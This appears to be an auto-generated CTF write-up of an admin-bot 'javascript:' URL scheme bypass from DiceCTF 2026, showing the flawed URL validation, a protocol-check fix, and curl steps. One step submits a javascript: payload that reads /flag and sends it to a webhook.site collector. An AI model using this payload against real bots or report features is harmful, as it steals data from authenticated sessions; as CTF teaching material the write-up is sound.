# CTF Web - Client-Side Attacks - Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-878119CD17D23666`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#admin-bot-javascript-url-scheme-bypass-dicectf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Mirror Temple): Admin bot navigates to user-supplied URL, validates with new URL() which only checks syntax — not protocol scheme. javascript: URLs pass validation and execute arbitrary JS in the bot's authenticated context.

## Concept

Apply the documented Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (Mirror Temple): Admin bot navigates to user-supplied URL, validates with new URL() which only checks syntax — not protocol scheme. javascript: URLs pass validation and execute arb
- Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026)

## Tools

curl, file

## Phases

### analysis: Recognize Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026)

(Mirror Temple): Admin bot navigates to user-supplied URL, validates with new URL() which only checks syntax — not protocol scheme. javascript: URLs pass validation and execute arbitrary JS in the bot's authenticated context.

### exploitation: Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026)

Apply the documented admin bot javascript: url scheme bypass (dicectf 2026) technique with challenge-specific parameters and inspect the result.

```javascript
try {
  new URL(targetUrl)   // Accepts javascript:, data:, file:, etc.
} catch {
  process.exit(1)
}
await page.goto(targetUrl, { waitUntil: "domcontentloaded" })
```

### analysis: Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026) (implementation 2)

Apply the documented admin bot javascript: url scheme bypass (dicectf 2026) technique with challenge-specific parameters and inspect the result.

```bash
# 1. Create authenticated session (bot requires valid cookie)
curl -i -X POST 'https://target/postcard-from-nyc' \
  --data-urlencode 'name=test' \
  --data-urlencode 'flag=' \
  --data-urlencode 'portrait='
# Extract save=... cookie from Set-Cookie header

# 2. Submit javascript: URL to report endpoint
curl -X POST 'https://target/report' \
  -H 'Cookie: save=YOUR_COOKIE' \
  --data-urlencode "url=javascript:fetch('/flag').then(r=>r.text()).then(f=>location='https://webhook.site/ID/?flag='+encodeURIComponent(f))"
```

### analysis: Admin Bot javascript: URL Scheme Bypass (DiceCTF 2026) (implementation 3)

Apply the documented admin bot javascript: url scheme bypass (dicectf 2026) technique with challenge-specific parameters and inspect the result.

```javascript
const u = new URL(targetUrl)
if (!['http:', 'https:'].includes(u.protocol)) {
  process.exit(1)
}
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#admin-bot-javascript-url-scheme-bypass-dicectf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
